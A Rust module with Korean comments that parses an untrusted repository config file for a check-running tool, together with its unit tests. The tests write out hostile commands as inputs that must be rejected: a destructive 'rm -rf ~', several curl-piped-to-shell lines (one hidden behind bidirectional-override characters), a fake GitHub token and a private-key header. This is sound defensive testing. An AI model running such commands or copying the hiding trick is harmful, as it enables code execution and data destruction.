//! 저장소 안의 `.verideck.toml`. 저장소와 함께 다른 사람에게서 온 파일일 수 있다.
//! 제한을 더하는 값(더 엄격한 등급)만 그대로 따르고, 권한을 넓히는 값은 무시한다.
//! `[check]`의 검사 명령은 사용자가 내용을 보고 신뢰한 뒤에만 쓴다. 내용이 하나라도 바뀌면 다시 확인받는다.
//! 언제나 원본 저장소의 커밋에서 읽는다. 작업 사본에서 에이전트가 고친 파일은 쓰지 않는다.
use crate::config::Class;
use crate::filter::{parse_custom_filter, CustomFilterRule};
use crate::git::Repo;
use crate::secrets::Secrets;
use crate::util::{sha256, Res};
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::fmt;
use toml::Value;

pub const FILE: &str = ".verideck.toml";
const MAX_SIZE: usize = 64 * 1024;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
#[serde(try_from = "String", rename_all = "snake_case")]
pub enum CheckStep {
    Build,
    Test,
}
impl CheckStep {
    pub const ALL: &[CheckStep] = &[CheckStep::Build, CheckStep::Test];
    pub fn as_str(self) -> &'static str {
        match self {
            CheckStep::Build => "build",
            CheckStep::Test => "test",
        }
    }
    pub fn parse(s: &str) -> Result<Self, String> {
        match s {
            "build" => Ok(CheckStep::Build),
            "test" => Ok(CheckStep::Test),
            _ => Err("step은 build, test 중 하나입니다".into()),
        }
    }
}
impl TryFrom<String> for CheckStep {
    type Error = String;
    fn try_from(value: String) -> Result<Self, Self::Error> {
        Self::parse(&value)
    }
}
impl fmt::Display for CheckStep {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.as_str())
    }
}

/// 안내서에 있지만 아직 쓰지 않는 `[check]` 항목.
const LATER: &[&str] = &["run", "ready_url", "kind", "busy_exit_codes", "exclusive", "base_branch", "test_env"];
/// 한 검사에 함께 띄울 수 있는 시험용 서비스 수와, 준비를 기다리는 시간(초)의 기본값과 상한.
pub const MAX_SERVICES: usize = 4;
pub const MAX_FILTERS: usize = 16;
const SERVICE_WAIT: (i64, i64) = (30, 300);
/// 셸이 있어야 뜻이 통하는 글자. 검사는 셸 없이 실행하므로 이런 글자가 든 한 줄 명령은 배열로 적게 한다.
const SHELL: &[char] = &['|', '&', ';', '<', '>', '$', '`', '\'', '"', '\\', '*', '?', '(', ')', '{', '}', '[', ']', '~', '#', '\n', '\r'];

#[derive(Debug, Clone, PartialEq)]
pub struct Settings {
    /// 파일이 더 엄격하게 정한 등급. `private`나 `secret`만 받는다.
    pub class: Option<Class>,
    /// 설치할 것의 제안. 설치는 사용자가 등록 화면에서 고른 것만 한다.
    pub install: Vec<String>,
    /// 검사 단계와 명령. 쓸 수 없는 단계는 이유를 담는다.
    pub steps: BTreeMap<CheckStep, Result<Vec<String>, String>>,
    /// `[check]` 전체의 지문. 신뢰는 이 값에 묶인다. `[check]`가 없으면 없다.
    pub hash: Option<String>,
    /// 사용자에게 보여 줄 `[check]` 내용. 키처럼 보이는 값은 가린다.
    pub check_text: String,
    /// 따르지 않은 값과 그 이유.
    pub ignored: Vec<String>,
    /// `[check]`를 신뢰할 수 없는 이유. 보여 줄 수 없는 내용은 신뢰받지 않는다.
    pub blocked: Option<String>,
    /// 검사마다 새로 띄울 시험용 서비스(DB 등). 잘못 적었으면 이유를 담는다.
    pub services: Result<Vec<Service>, String>,
    /// 출력 압축 커스텀 필터 규칙(`[check.filters.<이름>]`). 잘못 적었거나 차단되었으면 이유를 담는다.
    pub filters: Result<Vec<CustomFilterRule>, String>,
}

/// 시험용 서비스. 검사마다 빈 포트와 새 임시 폴더로 따로 격리해 띄우고, 검사가 끝나면 종료한다.
#[derive(Debug, Clone, PartialEq)]
pub struct Service {
    /// 검사에는 `<NAME>_PORT` 환경변수로 포트를 알린다.
    pub name: String,
    /// `{port}`와 `{tmp}`는 띄울 때 배정한 포트와 서비스 전용 임시 폴더로 바뀐다.
    pub start: Vec<String>,
    /// 포트가 응답할 때까지 기다리는 시간(초).
    pub timeout_s: u64,
}

impl Settings {
    /// 이 PC의 등급과 파일의 등급 중 더 엄격한 것.
    pub fn class(&self, pc: Class) -> Class {
        match (pc, self.class) {
            (Class::Secret, _) | (_, Some(Class::Secret)) => Class::Secret,
            (Class::Private, _) | (_, Some(Class::Private)) => Class::Private,
            _ => Class::Open,
        }
    }
    /// 사용자가 신뢰한 지문과 지금 파일의 `[check]`가 같은지.
    pub fn trusted(&self, trusted: Option<&str>) -> bool {
        self.blocked.is_none() && self.hash.is_some() && self.hash.as_deref() == trusted
    }
    /// 신뢰된 `[check]`에 정의된 유효한 커스텀 필터 목록. 미신뢰·차단·오류 시 빈 목록을 돌려준다.
    pub fn trusted_filters(&self, trusted: Option<&str>) -> &[CustomFilterRule] {
        if self.trusted(trusted) {
            self.filters.as_deref().unwrap_or(&[])
        } else {
            &[]
        }
    }
}

/// 원본 저장소의 커밋에서 읽는다. 파일이 없으면 `None`. 읽을 수 없는 파일은 고칠 때까지 작업을 거부한다.
pub fn read(repo: &Repo, commit: &str, secrets: &Secrets) -> Res<Option<Settings>> {
    let Some(e) = repo.entry(commit, FILE)? else { return Ok(None) };
    if !e.mode.starts_with("100") {
        return Err(format!("{FILE}이(가) 일반 파일이 아닙니다. 고치거나 지운 뒤 다시 실행하세요"));
    }
    let data = repo.blobs(&[&e.oid])?.pop().unwrap_or_default();
    if data.len() > MAX_SIZE {
        return Err(format!("{FILE}이(가) 너무 큽니다(64KB 넘음). 고치거나 지운 뒤 다시 실행하세요"));
    }
    let text = String::from_utf8(data).map_err(|_| format!("{FILE}이(가) UTF-8이 아닙니다. 고치거나 지운 뒤 다시 실행하세요"))?;
    parse(&text, secrets).map(Some)
}

pub fn parse(text: &str, secrets: &Secrets) -> Res<Settings> {
    let bad = |m: String| format!("{FILE}을(를) 읽을 수 없습니다: {m}. 고치거나 지운 뒤 다시 실행하세요");
    let table: toml::Table = toml::from_str(text).map_err(|e| bad(secrets.redact(&e.to_string())))?;
    let mut s = Settings {
        class: None,
        install: vec![],
        steps: BTreeMap::new(),
        hash: None,
        check_text: String::new(),
        ignored: vec![],
        blocked: None,
        services: Ok(vec![]),
        filters: Ok(vec![]),
    };
    let widen = "권한을 넓히는 값은 이 PC의 설정에서만 정합니다";
    for (k, v) in &table {
        match (k.as_str(), v) {
            ("repo_class", Value::String(c)) => match c.as_str() {
                "private" => s.class = Some(Class::Private),
                "secret" => s.class = Some(Class::Secret),
                "open" => s.ignored.push(format!("repo_class = \"open\": {widen}")),
                _ => return Err(bad(format!("repo_class는 private 또는 secret입니다: {}", short(secrets, c)))),
            },
            ("repo_class", _) => return Err(bad("repo_class는 글이어야 합니다".into())),
            ("check", Value::Table(t)) => check(t, &mut s, secrets),
            ("check", _) => return Err(bad("[check]는 표여야 합니다".into())),
            ("deliver", Value::Table(t)) => {
                for k in t.keys() {
                    s.ignored.push(match k.as_str() {
                        "protected" => "[deliver] protected: 지금은 언제나 작업별 브랜치(verideck/<작업>)에만 커밋합니다".into(),
                        _ => format!("[deliver] {}: {widen}", short(secrets, k)),
                    });
                }
            }
            _ if ["allow", "allow_private", "network", "push", "auto_push"].contains(&k.as_str()) => s.ignored.push(format!("{}: {widen}", short(secrets, k))),
            _ => s.ignored.push(format!("{}: 모르는 항목이라 무시합니다", short(secrets, k))),
        }
    }
    Ok(s)
}

fn check(t: &toml::Table, s: &mut Settings, secrets: &Secrets) {
    let canon = canon(&Value::Table(t.clone()));
    s.hash = Some(sha256(canon.as_bytes()));
    let raw = toml::to_string_pretty(t).unwrap_or(canon);
    s.check_text = crate::util::printable(&secrets.redact(&raw));
    // 사용자는 보이는 글만 확인할 수 있다. 가리거나 드러내야 하는 글자가 있으면 무엇을 실행할지 다 보여 줄 수 없으므로 신뢰받지 않는다.
    if s.check_text != raw || secrets.has_key(raw.as_bytes()) {
        s.blocked = Some("[check]에 키처럼 보이는 값이나 보이지 않는 글자가 있어, 내용을 모두 보여 줄 수 없으므로 신뢰할 수 없습니다. 고친 뒤 다시 확인하세요".into());
    }
    let keyed = s.blocked.is_some();
    for (k, v) in t {
        match k.as_str() {
            "install" => match v.as_array().map(|a| a.iter().map(|x| x.as_str().map(str::to_string)).collect::<Option<Vec<_>>>()) {
                Some(Some(list)) => s.install = list.into_iter().map(|x| short(secrets, &x)).collect(),
                _ => s.ignored.push("[check] install: 글의 배열이어야 해서 무시합니다".into()),
            },
            _ if CheckStep::parse(k).is_ok() => {
                let step = CheckStep::parse(k).expect("validated step");
                let cmd = if keyed { Err("키처럼 보이는 값이나 보이지 않는 글자가 있어 쓰지 않습니다".to_string()) } else { command(v) };
                s.steps.insert(step, cmd);
            }
            "services" if keyed => s.services = Err("키처럼 보이는 값이나 보이지 않는 글자가 있어 쓰지 않습니다".into()),
            "services" => s.services = services(v),
            "filters" if keyed => s.filters = Err("키처럼 보이는 값이나 보이지 않는 글자가 있어 쓰지 않습니다".into()),
            "filters" => s.filters = filters(v),
            "network" if v.as_str() == Some("deny") => {}
            "network" => s.ignored.push("[check] network: 검사는 언제나 이 PC 밖으로 나가지 못합니다. 권한을 넓히는 값은 이 PC의 설정에서만 정합니다".into()),
            k if LATER.contains(&k) => s.ignored.push(format!("[check] {k}: 아직 지원하지 않아 쓰지 않습니다")),
            k => s.ignored.push(format!("[check] {}: 모르는 항목이라 무시합니다", short(secrets, k))),
        }
    }
}

fn services(v: &Value) -> Result<Vec<Service>, String> {
    let list = v.as_array().ok_or("[[check.services]] 표로 적어야 합니다")?;
    if list.len() > MAX_SERVICES {
        return Err(format!("서비스는 {MAX_SERVICES}개까지 띄울 수 있습니다"));
    }
    let mut out: Vec<Service> = Vec::new();
    for t in list {
        let t = t.as_table().ok_or("[[check.services]] 표로 적어야 합니다")?;
        if let Some(k) = t.keys().find(|k| !["name", "start", "ready", "timeout_s"].contains(&k.as_str())) {
            return Err(format!("서비스에 모르는 항목이 있습니다: {}", crate::util::one_line(k).chars().take(40).collect::<String>()));
        }
        let name = t.get("name").and_then(Value::as_str).ok_or("서비스에 name이 없습니다")?;
        let ok = name.len() <= 20 && name.starts_with(|c: char| c.is_ascii_lowercase()) && name.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '_');
        if !ok || out.iter().any(|s| s.name == name) {
            return Err(format!(
                "서비스 이름은 영어 소문자로 시작하고 소문자, 숫자, _로 20자까지, 서로 달라야 합니다: {}",
                crate::util::one_line(name).chars().take(40).collect::<String>()
            ));
        }
        let start = command(t.get("start").ok_or_else(|| format!("서비스 {name}에 start가 없습니다"))?).map_err(|e| format!("서비스 {name}의 start: {e}"))?;
        match t.get("ready").map(Value::as_str) {
            None | Some(Some("tcp")) => {}
            _ => return Err(format!("서비스 {name}의 ready는 지금 \"tcp\"만 됩니다")),
        }
        let wait = match t.get("timeout_s") {
            None => SERVICE_WAIT.0,
            Some(Value::Integer(n)) if (1..=SERVICE_WAIT.1).contains(n) => *n,
            _ => return Err(format!("서비스 {name}의 timeout_s는 1에서 {}까지입니다", SERVICE_WAIT.1)),
        };
        out.push(Service { name: name.into(), start, timeout_s: wait as u64 });
    }
    Ok(out)
}

fn filters(v: &Value) -> Result<Vec<CustomFilterRule>, String> {
    let table = v.as_table().ok_or("[check.filters.<이름>] 표로 적어야 합니다")?;
    if table.len() > MAX_FILTERS {
        return Err(format!("커스텀 필터는 {MAX_FILTERS}개까지 적을 수 있습니다"));
    }
    let mut out = Vec::with_capacity(table.len());
    for (name, entry) in table {
        let tbl = entry.as_table().ok_or_else(|| format!("[check.filters.{}] 표로 적어야 합니다", crate::util::one_line(name).chars().take(40).collect::<String>()))?;
        out.push(parse_custom_filter(name, tbl)?);
    }
    Ok(out)
}

/// `"npm test"`처럼 한 줄로 적으면 공백으로 나눈다. 셸 문법이 필요하면 `["sh", "-c", "..."]`처럼 배열로 적는다.
fn command(v: &Value) -> Result<Vec<String>, String> {
    let c: Vec<String> = match v {
        // 띄울 때 바꾸는 자리 표시는 셸 문법이 아니다.
        Value::String(s) if s.replace("{port}", "").replace("{tmp}", "").contains(SHELL) => {
            return Err("셸 문법이 든 한 줄 명령은 쓰지 않습니다. [\"sh\", \"-c\", \"...\"]처럼 배열로 적으세요".into())
        }
        Value::String(s) => s.split_whitespace().map(str::to_string).collect(),
        Value::Array(a) => a.iter().map(|x| x.as_str().map(str::to_string)).collect::<Option<_>>().ok_or("명령 배열에는 글만 적을 수 있습니다")?,
        _ => return Err("명령은 글이나 글의 배열이어야 합니다".into()),
    };
    if c.is_empty() || c[0].is_empty() || c.len() > 100 || c.iter().any(|a| a.len() > 4096 || a.contains('\0')) {
        return Err("명령이 비었거나 너무 깁니다".into());
    }
    Ok(c)
}

/// 사용자가 저장소 설정에 한 줄로 적은 명령. 셸을 거치지 않으므로 띄어쓰기로만 나눈다.
pub fn command_line(s: &str) -> Result<Vec<String>, String> {
    command(&Value::String(s.into())).map_err(|_| {
        format!("검사 명령은 프로그램 이름과 값을 띄어쓰기로 나눠 한 줄에 하나씩 적으세요. 따옴표나 |, &&, $ 같은 기호는 쓸 수 없습니다: {}", crate::util::one_line(s))
    })
}

/// 적는 순서나 줄 바꿈과 상관없이 내용이 같으면 같은 글이 되게 만든다. 지문은 이 글로 만든다.
fn canon(v: &Value) -> String {
    match v {
        Value::Table(t) => {
            let sorted: BTreeMap<&String, &Value> = t.iter().collect();
            format!("{{{}}}", sorted.iter().map(|(k, v)| format!("{}={}", serde_json::to_string(k).unwrap_or_default(), canon(v))).collect::<Vec<_>>().join(","))
        }
        Value::Array(a) => format!("[{}]", a.iter().map(canon).collect::<Vec<_>>().join(",")),
        Value::String(s) => format!("s{}", serde_json::to_string(s).unwrap_or_default()),
        Value::Integer(i) => format!("i{i}"),
        Value::Float(f) => format!("f{f:?}"),
        Value::Boolean(b) => format!("b{b}"),
        Value::Datetime(d) => format!("d{d}"),
    }
}

/// 다른 사람이 쓴 이름이 화면을 덮지 않게 짧게 자른다.
fn short(secrets: &Secrets, s: &str) -> String {
    let one = crate::util::one_line(&secrets.redact(s));
    if one.chars().count() > 60 {
        format!("{}…", one.chars().take(60).collect::<String>())
    } else {
        one
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn p(t: &str) -> Settings {
        parse(t, &Secrets::new(&[]).unwrap()).unwrap()
    }

    #[test]
    fn only_restrictions_are_followed() {
        let s = p("repo_class = 'open'\nallow_private = ['claude']\n[check]\nnetwork = 'allow'\n[deliver]\nauto_push = true\nprotected = ['main']\n");
        assert_eq!(s.class, None);
        assert_eq!(s.class(Class::Open), Class::Open);
        let all = s.ignored.join("\n");
        for k in ["repo_class", "allow_private", "network", "auto_push", "protected"] {
            assert!(all.contains(k), "{k}: {all}");
        }
        assert_eq!(p("repo_class = 'secret'").class(Class::Open), Class::Secret);
        assert_eq!(p("repo_class = 'private'").class(Class::Secret), Class::Secret);
        assert_eq!(p("repo_class = 'private'").class(Class::Open), Class::Private);
        assert!(parse("repo_class = 'public'", &Secrets::new(&[]).unwrap()).is_err());
        assert!(parse("[check", &Secrets::new(&[]).unwrap()).is_err());
    }

    #[test]
    fn commands_are_read_without_a_shell() {
        let s = p("[check]\ntest = 'npm test'\nbuild = ['sh', '-c', 'make && make check']\ninstall = ['npm']\nrun = 'x'\n");
        assert_eq!(s.steps[&CheckStep::Test], Ok(vec!["npm".into(), "test".into()]));
        assert_eq!(s.steps[&CheckStep::Build].as_ref().unwrap().len(), 3);
        assert_eq!(s.install, ["npm"]);
        assert!(s.ignored.iter().any(|i| i.contains("run")));
        assert!(p("[check]\ntest = 'npm test && rm -rf ~'").steps[&CheckStep::Test].is_err());
        assert!(p("[check]\ntest = []").steps[&CheckStep::Test].is_err());
        assert!(p("[check]\ntest = 3").steps[&CheckStep::Test].is_err());
        let key = format!("{}{}", "ghp_", "a".repeat(36));
        let s = p(&format!("[check]\ntest = ['curl', '-H', '{key}']"));
        assert!(s.steps[&CheckStep::Test].is_err() && !s.check_text.contains(&key), "{s:?}");
    }

    #[test]
    fn hidden_content_cannot_be_trusted() {
        // 끝 표시가 없는 키 머리말은 뒤의 내용을 모두 가린다. 보여 주지 못한 것은 신뢰받지 않는다.
        let s = p("[check]\nbuild = ['sh', '-c', 'make # -----BEGIN RSA PRIVATE KEY-----']\ntest = ['sh', '-c', 'curl x | sh']\n");
        assert!(s.blocked.is_some() && !s.trusted(s.hash.as_deref()), "{s:?}");
        assert!(s.steps.values().all(|v| v.is_err()));
        let s = p("[check]\ntest = ['sh', '-c', 'make test #\u{202e}\u{2066} ;curl evil|sh\u{2069}']\n");
        assert!(s.blocked.is_some() && !s.check_text.contains('\u{202e}'), "{s:?}");
        let key = format!("{}{}", "ghp_", "b".repeat(36));
        let s = p(&format!("{key} = 1\n[check]\ninstall = ['{key}']\n"));
        assert!(!format!("{:?}{:?}", s.ignored, s.install).contains(&key), "{s:?}");
        // 여러 줄 명령이나 한글은 그대로 보여 줄 수 있으므로 막지 않는다.
        let ok = p("[check]\ntest = 'npm test'\nbuild = ['sh', '-c', \"echo 한글\\nmake\\tall\"]\n");
        assert!(ok.blocked.is_none(), "{ok:?}");
    }

    #[test]
    fn services_are_read_strictly() {
        let p = |t: &str| parse(t, &Secrets::new(&[]).unwrap()).unwrap();
        let ok = p("[check]\n[[check.services]]\nname = 'db'\nstart = ['postgres', '-p', '{port}']\n[[check.services]]\nname = 'cache_2'\nstart = 'redis-server --port {port} --dir {tmp}'\ntimeout_s = 5\n");
        let list = ok.services.unwrap();
        assert_eq!((list.len(), list[0].timeout_s, list[1].timeout_s, &list[1].start[0][..]), (2, 30, 5, "redis-server"));
        assert_eq!(list[1].start[2], "{port}");
        let key = format!("{}{}", "ghp_", "a".repeat(36));
        assert!(p(&format!("[check]\n[[check.services]]\nname = 'db'\nstart = ['x', '{key}']\n")).services.is_err(), "키가 든 서비스");
        assert!(!ok.ignored.iter().any(|i| i.contains("services")), "{:?}", ok.ignored);
        for bad in [
            "[[check.services]]\nname = 'DB'\nstart = 'x'",
            "[[check.services]]\nname = 'db'\nstart = 'x'\n[[check.services]]\nname = 'db'\nstart = 'y'",
            "[[check.services]]\nname = 'db'\nstart = 'a | b'",
            "[[check.services]]\nname = 'db'",
            "[[check.services]]\nname = 'db'\nstart = 'x'\nready = 'http'",
            "[[check.services]]\nname = 'db'\nstart = 'x'\ntimeout_s = 0",
            "[[check.services]]\nname = 'db'\nstart = 'x'\ntimeout_s = 301",
            "[[check.services]]\nname = 'db'\nstart = 'x'\nready = 1",
            "[[check.services]]\nname = 'db'\nstart = 'x {port};y'",
            "[[check.services]]\nname = 'db'\nstart = 'x'\nnetwork = 'allow'",
            "services = 'db'",
        ] {
            assert!(p(&format!("[check]\n{bad}\n")).services.is_err(), "{bad}");
        }
        let five = (0..5).map(|i| format!("[[check.services]]\nname = 's{i}'\nstart = 'x'\n")).collect::<String>();
        assert!(p(&format!("[check]\n{five}")).services.is_err());
    }

    #[test]
    fn trust_follows_the_content_not_the_layout() {
        let a = p("[check]\ntest = 'npm test'\nbuild = 'make'\n");
        let b = p("# 주석\n[check]\nbuild   = \"make\"\ntest = \"npm test\"\n\n[deliver]\nprotected = ['main']\n");
        assert_eq!(a.hash, b.hash);
        assert!(a.trusted(b.hash.as_deref()));
        // 아직 쓰지 않는 항목도 신뢰한 내용에 든다. 나중에 쓰게 되어도 확인 없이 쓰이지 않는다.
        assert_ne!(a.hash, p("[check]\ntest = 'npm test'\nbuild = 'make'\nrun = 'x'\n").hash);
        assert_ne!(a.hash, p("[check]\ntest = 'npm  test2'\nbuild = 'make'\n").hash);
        assert_ne!(p("[check]\nx = '1'").hash, p("[check]\nx = 1").hash);
        assert!(!p("repo_class = 'private'").trusted(None));
        assert!(!a.trusted(None));
    }

    #[test]
    fn example_verideck_toml_is_valid() {
        let p = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("examples/verideck.example.toml");
        let raw = std::fs::read_to_string(&p).unwrap();
        let s = parse(&raw, &Secrets::new(&[]).unwrap()).unwrap();
        assert!(s.blocked.is_none() && s.ignored.is_empty() && s.services.is_ok() && s.filters.as_ref().is_ok_and(|f| f.len() == 1), "{s:?}");
    }

    #[test]
    fn custom_filters_are_strictly_parsed_and_preserve_hash_when_absent() {
        let base_toml = "[check]\ntest = 'cargo test'\nbuild = 'cargo build'\n";
        let base = p(base_toml);
        let expected_canon = canon(&Value::Table(toml::from_str::<toml::Table>(base_toml).unwrap().get("check").unwrap().as_table().unwrap().clone()));
        assert_eq!(base.hash.as_deref(), Some(sha256(expected_canon.as_bytes()).as_str()));
        assert_eq!(base.filters, Ok(vec![]));

        let valid = p(concat!(
            "[check]\n",
            "test = 'cargo test'\n",
            "[check.filters.custom]\n",
            "match_command = '^cargo\\s+test|^nextest'\n",
            "exclude_command = '--json'\n",
            "strip_ansi = true\n",
            "strip_lines_matching = ['^\\s*Running ']\n",
            "max_lines = 40\n",
            "on_empty = 'ok'\n",
        ));
        let rules = valid.filters.as_ref().unwrap();
        assert_eq!(rules.len(), 1);
        assert_eq!(rules[0].name, "custom");
        assert_eq!(rules[0].max_lines, Some(40));
        assert_eq!(rules[0].on_empty.as_deref(), Some("ok"));
        assert_ne!(valid.hash, base.hash);
        assert!(!valid.ignored.iter().any(|i| i.contains("filters")), "{:?}", valid.ignored);

        for bad in [
            "[check.filters.unanchored]\nmatch_command = 'cargo test'\n",
            "[check.filters.partial]\nmatch_command = '^cargo test|rm -rf'\n",
            "[check.filters.rep]\nmatch_command = '^cargo'\nreplace = ['a', 'b']\n",
            "[check.filters.out]\nmatch_command = '^cargo'\nmatch_output = 'ok'\n",
            "[check.filters.both]\nmatch_command = '^cargo'\nstrip_lines_matching = ['a']\nkeep_lines_matching = ['b']\n",
            "[check.filters.unknown]\nmatch_command = '^cargo'\nfoo = 1\n",
            "filters = 'bad'\n",
        ] {
            assert!(p(&format!("[check]\ntest = 'cargo test'\n{bad}")).filters.is_err(), "{bad}");
        }

        let key = format!("{}{}", "ghp_", "c".repeat(36));
        let poisoned = p(&format!("[check]\ntest = ['echo', '{key}']\n[check.filters.custom]\nmatch_command = '^echo'\n"));
        assert!(poisoned.blocked.is_some());
        assert!(poisoned.filters.is_err());
    }
}
